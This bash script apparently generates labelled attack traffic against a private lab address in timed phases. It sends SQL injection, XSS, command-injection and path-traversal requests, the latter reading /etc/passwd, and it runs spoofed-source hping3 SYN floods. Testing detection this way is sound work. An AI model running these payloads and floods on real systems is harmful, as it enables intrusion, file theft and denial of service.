#!/bin/bash
TARGET="192.168.1.215"
DURATION=30
BREAK=300

log() { echo "[$(date +'%H:%M:%S')] $1 - $2"; }
rest() { echo "  Resting ${BREAK}s..."; sleep $BREAK; }

echo "========================================"
echo "Web + Spoofing Test (${DURATION}s each)"
echo "Start: $(date)"
echo "========================================"

echo ""; echo "=== [1/6] Web_SQLi ==="
log "Web_SQLi" "start"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
    curl -s "http://$TARGET:5000/api/search?q=' OR 1=1--" -o /dev/null
    curl -s "http://$TARGET:5000/api/login" -X POST -d "username=' OR '1'='1&password=x" -o /dev/null
    sleep 0.2
done
log "Web_SQLi" "end"
rest

echo ""; echo "=== [2/6] Web_XSS ==="
log "Web_XSS" "start"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
    curl -s "http://$TARGET:5000/api/search?q=<script>alert(1)</script>" -o /dev/null
    curl -s "http://$TARGET:5000/api/users?name=<svg onload=alert(1)>" -o /dev/null
    sleep 0.2
done
log "Web_XSS" "end"
rest

echo ""; echo "=== [3/6] Web_CmdInjection ==="
log "Web_CmdInjection" "start"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
    curl -s "http://$TARGET:5000/api/command" -X POST -H "Content-Type: application/json" -d '{"cmd":"ls; cat /etc/passwd"}' -o /dev/null
    curl -s "http://$TARGET:5000/api/debug?cmd=id" -o /dev/null
    sleep 0.2
done
log "Web_CmdInjection" "end"
rest

echo ""; echo "=== [4/6] Web_Traversal ==="
log "Web_Traversal" "start"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
    curl -s "http://$TARGET:5000/api/files?path=../../etc/passwd" -o /dev/null
    curl -s "http://$TARGET:5000/logs?file=../../etc/hosts" -o /dev/null
    sleep 0.2
done
log "Web_Traversal" "end"
rest

echo ""; echo "=== [5/6] Spoofing_HTTP ==="
log "Spoofing_HTTP" "start"
timeout $DURATION hping3 --spoof 192.168.1.100 -S -i u1000 -p 80 $TARGET -q
log "Spoofing_HTTP" "end"
rest

echo ""; echo "=== [6/6] Spoofing_Flask ==="
log "Spoofing_Flask" "start"
timeout $DURATION hping3 --spoof 192.168.1.100 -S -i u1000 -p 5000 $TARGET -q
log "Spoofing_Flask" "end"

echo ""; echo "Test complete! $(date)"
